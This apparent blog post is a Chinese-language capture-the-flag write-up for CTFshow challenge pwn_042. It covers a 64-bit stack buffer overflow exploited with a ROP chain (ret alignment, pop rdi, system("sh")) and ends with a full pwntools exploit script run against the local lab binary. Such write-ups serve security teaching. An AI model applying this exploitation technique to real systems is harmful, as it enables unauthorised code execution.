---
title: "CTFshow PWN 入门 pwn_042（64位栈溢出 ROP：system(\"sh\") + 栈对齐）"
date: "2026-12-07"
category: "Pwn"
platform: "CTFshow"
tags: ["Pwn", "栈溢出", "ROP", "64位", "栈对齐"]
summary: "64 位版本下利用 useful() 中的 \"sh\" 字符串（0x400872）替代 \"/bin/sh\"；通过 offset = 18 溢出，使用 ret（0x40053e）对齐栈后，再用 pop rdi ; ret（0x400843）传参调用 system@plt（0x400560）。"
attachments:
  - file: "files/pwn"
    title: "题目附件 pwn"
    note: "ELF 可执行文件"
  - file: "files/exp.py"
    title: "EXP 脚本"
    note: "pwntools 解题脚本"
---

## 题目信息

- **题目名称**：`pwn_042`
- **题目来源**：CTFshow — PWN — 入门（`03_栈溢出`）
- **题目提示**：`It has system, but don't have '/bin/sh'. Find something to replace it!`
- **目标**：本题是 `pwn_041` 的 **64 位版本**，同样没有 `"/bin/sh"` 字符串，需要利用 `useful()` 中的 `"sh"`，并通过 64 位寄存器传参（`pop rdi ; ret`）与 `ret` 栈对齐调用 `system("sh")`。

使用 `checksec pwn` 查看程序架构与保护机制：

![checksec 检查结果](/assets/posts/ctfshow-pwn-042/checksec.png)

- `Arch: amd64-64-little`：64 位小端序 ELF 可执行文件（通过 `RDI` 传递第 1 个参数）。
- `Stack: No canary found`：未开启 Canary 栈保护。
- `NX: NX enabled`：栈不可执行，需使用 ROP 链复用程序已有函数与数据。
- `PIE: No PIE (0x400000)`：未开启地址随机化，PLT 与 `.rodata` 地址固定。
- `Stripped: No`：保留符号表。

## 解题步骤

### 1. 静态分析：`ctfshow()` 与 `useful()`

1. 查看 `ctfshow()` 反编译伪代码：

![ctfshow 反编译伪代码](/assets/posts/ctfshow-pwn-042/ctfshow-ida.png)

```c
ssize_t ctfshow()
{
  _BYTE buf[10]; // [rsp+6h] [rbp-Ah] BYREF

  return read(fd: 0, buf, nbytes: 0x32u);
}
```

由 `[rbp-Ah]`（`0xA = 10` 字节）+ 64 位 Saved RBP（`8` 字节），得出覆盖到返回地址的偏移为 `offset = 18`。

2. 查看 `useful()` 与 `.rodata` 中的 `"sh"` 字符串：

![useful 反编译伪代码](/assets/posts/ctfshow-pwn-042/useful-ida.png)

![.rodata 段中的 sh 字符串 0x400872](/assets/posts/ctfshow-pwn-042/rodata-sh.png)

可以看到 `.rodata:0000000000400872` 处正是 `db 'sh',0`（以 `'\0'` 结尾的完整 `"sh"` 字符串），因此 `sh = 0x400872`。

3. 在 `.plt` 段确认 `_system` 入口地址为 `0x400560`：

![.plt 段中的 _system 地址 0x400560](/assets/posts/ctfshow-pwn-042/plt-system.png)

### 2. 查找 ROP Gadgets 与构造 64 位 ROP 链

分别查找 `ret` 与 `pop rdi ; ret`：

```text
ROPgadget --binary pwn | grep "ret"
0x000000000040053e : ret
```

- `ret = 0x40053e`：用于在调用 `system()` 前调整栈指针 `RSP`，满足 x86-64 System V ABI 的 16 字节栈对齐要求；
- `pop_rdi = 0x400843`：用于将紧随其后的 `sh`（`0x400872`）弹出到 `RDI` 寄存器作为 `system(command)` 的第 1 个参数；
- 整条 Payload 结构为：`b'a' * 18 + p64(ret) + p64(pop_rdi) + p64(sh) + p64(system)`（总长 `18 + 8 × 4 = 50` 字节，刚好满足 `read` 的 `0x32 = 50` 字节读取上限）。

### 3. EXP 与运行结果

```python
from pwn import *

p = process('./pwn')
offset = 18
ret = 0x000000000040053e
pop_rdi = 0x0000000000400843
sh = 0x0000000000400872
system = 0x0400560
payload = b'a' * offset + p64(ret) + p64(pop_rdi) + p64(sh) + p64(system)
p.sendline(payload)
p.interactive()
```

本地运行 `python3 exp.py` 成功拿到 shell 并执行 `ls`：

![本地运行 exp.py 成功拿到 shell](/assets/posts/ctfshow-pwn-042/exp-run.jpg)

## 复盘

- `pwn_041`（32 位）与 `pwn_042`（64 位）思路完全对应：都是用 `useful()` 里的 `"sh\x00"` 替代 `"/bin/sh"` 传给 `system()`；区别在于 64 位需要用 `pop rdi ; ret` 传参并加 `ret` 做栈对齐。
- 本题 `read` 上限为 `50` 字节，而 `18 + 8 × 4 = 50` 字节刚好卡满上限，写 64 位 ROP 链时顺手算一下总字节数能避免截断。
